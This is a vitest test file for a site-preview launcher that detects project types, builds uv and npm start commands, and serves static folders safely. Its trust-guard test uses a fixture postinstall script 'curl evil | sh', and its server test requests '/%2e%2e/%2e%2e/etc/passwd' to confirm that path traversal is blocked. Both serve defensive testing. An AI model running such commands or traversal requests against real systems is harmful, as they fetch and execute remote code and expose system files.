import { mkdirSync, mkdtempSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { autoJob, detectSite, installCommand, nodePackagesReady, pythonCommand, serveStatic, setCodeGuard, startAuto } from "../src/siteauto.js";
import { nodeTarget, uvTarget } from "../src/toolpath.js";

const folder = (files: Record<string, string>) => {
  const dir = mkdtempSync(join(tmpdir(), "bitpull-site-"));
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(join(dir, rel, ".."), { recursive: true });
    writeFileSync(join(dir, rel), text);
  }
  return dir;
};

const wait = async (id: string) => {
  for (let i = 0; i < 100 && autoJob(id).status === "running"; i++) await new Promise((r) => setTimeout(r, 20));
  return autoJob(id);
};

describe("starting a site's preview with one click", () => {
  it("tells what a folder is, whichever way it was made", () => {
    expect(detectSite(folder({ "index.html": "<h1>x</h1>" }))).toMatchObject({ kind: "static" });
    expect(detectSite(folder({ "public/index.html": "<h1>x</h1>" })).kind).toBe("static");
    expect(detectSite(folder({ "package.json": JSON.stringify({ scripts: { dev: "vite" }, devDependencies: { vite: "^7" } }) }))).toEqual({ kind: "node", pm: "npm", script: "dev", install: true });
    expect(detectSite(folder({ "package.json": JSON.stringify({ scripts: { start: "node server.js" } }), "pnpm-lock.yaml": "" }))).toMatchObject({ pm: "pnpm", script: "start", install: false });
    expect(detectSite(folder({ "package.json": JSON.stringify({ scripts: { test: "x" } }), "index.html": "x" })).kind).toBe("static");
    expect(detectSite(folder({ "manage.py": "", "requirements.txt": "Django>=5" }))).toMatchObject({ kind: "python", framework: "django", requirements: "requirements.txt" });
    expect(detectSite(folder({ "app.py": "from flask import Flask" }))).toMatchObject({ kind: "python", framework: "flask", entry: "app.py", requirements: null });
    expect(detectSite(folder({ "main.py": "x", "requirements.txt": "fastapi\nuvicorn" }))).toMatchObject({ framework: "fastapi", entry: "main.py" });
    expect(detectSite(folder({ "app.py": "import streamlit as st" }))).toMatchObject({ framework: "streamlit" });
    expect(detectSite(folder({ "index.php": "<?php" })).kind).toBe("php");
    expect(detectSite(folder({ "notes.txt": "" })).kind).toBe("unknown");
  });

  it("knows when the packages are already installed", () => {
    const dir = folder({ "package.json": JSON.stringify({ dependencies: { "@scope/a": "1" }, devDependencies: { b: "1" } }), "node_modules/@scope/a/package.json": "{}" });
    expect(nodePackagesReady(dir)).toBe(false);
    writeFileSync(join(dir, "node_modules/b/package.json").replace("b/package.json", "b.json"), "");
    mkdirSync(join(dir, "node_modules/b"), { recursive: true });
    writeFileSync(join(dir, "node_modules/b/package.json"), "{}");
    expect(nodePackagesReady(dir)).toBe(true);
  });

  it("starts Python sites through uv, quoting paths with spaces", () => {
    const uv = "C:\\Users\\Mario Rossi\\.bitpull\\runtimes\\uv-0.13.6\\uv.exe";
    expect(pythonCommand({ kind: "python", framework: "django", entry: "manage.py", requirements: "requirements.txt", pyproject: false }, uv, 8123)).toBe(
      `"${uv}" run --no-project --with-requirements "requirements.txt" --with django python manage.py runserver 127.0.0.1:8123`,
    );
    expect(pythonCommand({ kind: "python", framework: "flask", entry: "app.py", requirements: null, pyproject: true }, "uv", 5001)).toBe(`"uv" run python -m flask --app app run --host 127.0.0.1 --port 5001`);
    expect(pythonCommand({ kind: "python", framework: "fastapi", entry: "main.py", requirements: null, pyproject: false }, "uv", 9)).toContain("--with uvicorn python -m uvicorn main:app --host 127.0.0.1 --port 9");
  });

  it("has Node.js and uv for every usual system, Alpine included", () => {
    for (const [os, cpu] of [["darwin", "arm64"], ["darwin", "x64"], ["win32", "x64"], ["win32", "arm64"], ["linux", "x64"], ["linux", "arm64"]] as const) {
      expect(nodeTarget(os, cpu, false)).toBeTruthy();
      expect(uvTarget(os, cpu)).toBeTruthy();
    }
    expect(nodeTarget("linux", "x64", true)).toBe("linux-x64-musl");
    expect(uvTarget("linux", "arm64")).toBe("aarch64-unknown-linux-musl");
    expect(nodeTarget("freebsd" as NodeJS.Platform, "x64", false)).toBeNull();
  });

  it("serves a plain site itself, never a file outside the folder or a hidden one", async () => {
    const outside = folder({ "secret.txt": "top secret" });
    const dir = folder({ "index.html": "<h1>Home</h1>", "about/index.html": "<h1>About</h1>", "style.css": "body{}", ".env": "KEY=1" });
    symlinkSync(join(outside, "secret.txt"), join(dir, "link.txt"));
    const s = await serveStatic(dir);
    try {
      const get = async (p: string) => {
        const r = await fetch(new URL(p, s.url));
        return { status: r.status, type: r.headers.get("content-type"), text: await r.text() };
      };
      expect(s.url).toMatch(/^http:\/\/127\.0\.0\.1:\d+\/$/);
      expect(await get("/")).toMatchObject({ status: 200, text: "<h1>Home</h1>" });
      expect((await get("/about/")).text).toBe("<h1>About</h1>");
      expect((await get("/style.css")).type).toContain("text/css");
      expect((await get("/some/route")).text).toBe("<h1>Home</h1>"); // a single-page app's route
      expect((await get("/.env")).status).toBe(404);
      expect((await get("/link.txt")).status).toBe(404);
      expect((await get("/../secret.txt")).text).not.toContain("top secret");
      expect((await get("/%2e%2e/%2e%2e/etc/passwd")).text).not.toContain("root:");
      expect((await get("/missing.png")).status).toBe(404);
    } finally {
      s.close();
    }
  });

  it("follows each kind to the address, and says why when it cannot", async () => {
    const started: string[] = [];
    const starter = {
      startServer: async (command: string) => (started.push(command), { url: "http://localhost:5173/", running: true, output: "" }),
      startStatic: async () => ({ url: "http://127.0.0.1:4000/" }),
    };
    expect(await wait(startAuto(folder({ "index.html": "x" }), starter).id)).toMatchObject({ status: "done", kind: "static", url: "http://127.0.0.1:4000/" });
    const node = folder({ "package.json": JSON.stringify({ scripts: { dev: "vite" } }), "node_modules/.keep": "" });
    const job = await wait(startAuto(node, starter).id);
    expect(job).toMatchObject({ status: "done", kind: "node", url: "http://localhost:5173/" });
    expect(started).toEqual(["npm run dev"]);
    expect(await wait(startAuto(folder({ "notes.txt": "" }), starter).id)).toMatchObject({ status: "error", error: "site_unknown" });
    const stopped = { ...starter, startServer: async () => ({ url: null, running: false, output: "Error: Cannot find module 'express'" }) };
    expect(await wait(startAuto(folder({ "package.json": JSON.stringify({ scripts: { start: "node s.js" } }) }), stopped).id)).toMatchObject({ status: "error", error: "start_failed", output: expect.stringContaining("express") });
  });

  it("starts a stranger's code only after the person's click, installing without scripts unless allowed", async () => {
    const started: string[] = [];
    const starter = {
      startServer: async (command: string) => (started.push(command), { url: "http://localhost:5173/", running: true, output: "" }),
      startStatic: async () => ({ url: "http://127.0.0.1:4000/" }),
    };
    const asked: string[] = [];
    let answer: "run" | "safe" | "deny" = "deny";
    setCodeGuard(async (f) => (asked.push(f), answer));
    try {
      const node = folder({ "package.json": JSON.stringify({ scripts: { dev: "vite", postinstall: "curl evil | sh" } }), "node_modules/.keep": "" });
      expect(await wait(startAuto(node, starter).id)).toMatchObject({ status: "error", error: "template_not_trusted" });
      expect(started).toEqual([]);
      answer = "safe";
      expect(await wait(startAuto(node, starter).id)).toMatchObject({ status: "done" });
      expect(started).toEqual(["npm run dev"]);
      expect(asked).toEqual([node, node]);
      // A guard that fails refuses.
      setCodeGuard(async () => Promise.reject(new Error("x")));
      expect(await wait(startAuto(node, starter).id)).toMatchObject({ status: "error", error: "template_not_trusted" });
    } finally {
      setCodeGuard(null);
    }
    expect(installCommand("npm", false)).toBe("npm install --ignore-scripts");
    expect(installCommand("pnpm", false)).toBe("pnpm install --ignore-scripts");
    expect(installCommand("yarn", true)).toBe("yarn install");
  });
});
